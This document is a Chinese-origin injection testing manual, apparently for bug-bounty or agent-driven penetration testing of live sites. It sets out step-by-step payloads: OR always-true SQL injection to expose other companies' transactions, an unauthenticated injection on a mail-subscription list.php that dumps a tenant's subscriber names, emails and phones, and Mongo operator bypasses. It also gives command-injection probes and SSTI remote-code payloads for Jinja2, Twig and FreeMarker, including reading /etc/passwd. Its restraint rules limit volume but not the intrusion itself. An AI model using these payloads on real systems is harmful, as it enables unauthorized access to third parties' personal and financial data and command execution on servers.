> Once you enter the site, finish the standard checklist in `dig-scope` §4.2.1: test every filter parameter on any endpoint whose response shows a change in count/content; a whole block that only answers "please log in" is N/A. Pick the probe by stack (JSON/Mongo operators, ES search boxes, Java HQL/SpEL, SSTI when templates are involved; the SQL side still goes through quotes/booleans/time delay). After a 405, change the position, not just the encoding.
> Search the short table by title for "list filter OR + total" and "mail subscription iframe in the same directory list". WooYun statistics / sqlmap --os-shell / reverse shells / English attachments have been cut; vary the approach on site by stack, do not rely on the tutorial.

# Injection Vulnerability Test Manual (SQLi / Command Injection / SSTI)

## SQL Injection

### List filter OR + total (ES / search lists)

Lists like enterprise transactions, spending, employee rosters filter on `employeeName` / name / keyword, and the response carries `total` / `totalNum` / `totalSize`; the backend is often ES or "a search that can run a piece of SQL".

**This shot is risky.** `or (1)=(1)` on transactions/ES means "drop the tenant and the date and match the whole database". A total in the hundreds of millions is normal; one query can saturate the cluster, drag the list down, and dump another company's transactions onto your screen. Proof uses **the total number differential + a first row that is clearly not yours**, and then you stop.

1. First enter a string that does not exist; the result should be empty or a few rows.  
2. Then a boolean false: `')and (1)=(2)--` should still be empty (proves you can change the logic, and that the full database is not yet exposed).  
3. Only then the always-true form: `1')or (1)=(1)--+A` (`1=1` is blocked, so use `(1)=(1)`). **Fire only one shot.** Only look at total, keep pageSize at 1–5.  
4. Empty/one digit → hundreds of thousands, millions, hundreds of millions, and the first row is **another employee's / another company's** transaction — only then does it count. The proof ends there.  
5. **Constraint this shot only (OR always-true against ES/transaction full-database):** do not hammer/replay the same payload, do not max out pageSize, do not click next page/export, do not use sqlmap `--dump` / `--risk=3` for this shot, do not hit delete/update endpoints. Taking the cluster down does not count as proof.  
6. If fuzzy search treats `or` as a keyword, or the increase is all your own company's readable data → false positive, do not report. If ES only eats Query DSL and treats this SQL as a plain string → switch to DSL/`$where`, do not get stuck on it.

This is the opening, not the only thing you are allowed to test, and it is also **not** a ban on extracting data with any injection. UNION / time delay / error-based / WAF encoding / other injection entry points vary on site by stack; prefer time delay when it is safer than the OR always-true.

### Mail subscription iframe list in the same directory (the short table has a pointer)

Recognise: the mail subscription is embedded in an iframe; the `key` of the list in the same directory acts as authorization and is concatenated into SQL. Common skins: subscription-form skins / `alertform.../main/index.php?id=tenant`.

Attack (without logging in):

1. Copy the tenant id from the iframe  
2. Hit the list in the same directory: `GET /main/list.php?key=`  
3. `key` is concatenated into SQL as the authorization. `1' OR client_id=tenant LIMIT 1#` (this one shot only)

Counts as: the response contains that tenant's subscriber names/emails/phone numbers. Wrong Key / empty array is the control.

False positives: no list.php; key goes through constant comparison or is precompiled. A miss on a single site does not remove this line from the short table. Do not FOFA every customer with the same skin across the whole internet.

### Quick detection

Single quote / boolean false-true / time delay. After a 405, switch between query / json / header / path. For this OR+total shot, **do not** use sqlmap `--dump` / `--os-shell`.

### JSON / Mongo operators (by stack, do not spray quotes on every path)

`{"$ne":""}` / `{"$gt":""}` / `password[$ne]=x`. A login box is not a business parameter. It only counts if it exposes another principal or produces a stable differential.

## Command Injection

Common entry points: filename / ip / ping / conversion / diagnostics pages. Probes `;id` / `|id` / `$(id)` / delay `sleep 5`. Disproving is enough; do not use a reverse shell to your own machine as a tutorial.

## SSTI (Server-Side Template Injection)

### Detection Payloads

```
{{7*7}}          → if it returns 49, SSTI exists
${7*7}           → Java/FreeMarker
<%= 7*7 %>       → ERB (Ruby)
#{7*7}           → Ruby
*{7*7}           → Thymeleaf (Spring)
```

### Common framework exploitation

```python
# Jinja2 (Python/Flask)
{{config}}                           # information disclosure
{{''.__class__.__mro__[2].__subclasses__()}}  # get classes
# RCE:
{{''.__class__.__mro__[2].__subclasses__()[40]('/etc/passwd').read()}}

# Twig (PHP)
{{_self.env.registerUndefinedFilterCallback("exec")}}
{{_self.env.getFilter("id")}}

# FreeMarker (Java)
<#assign ex="freemarker.template.utility.Execute"?new()>
${ex("id")}
```

---
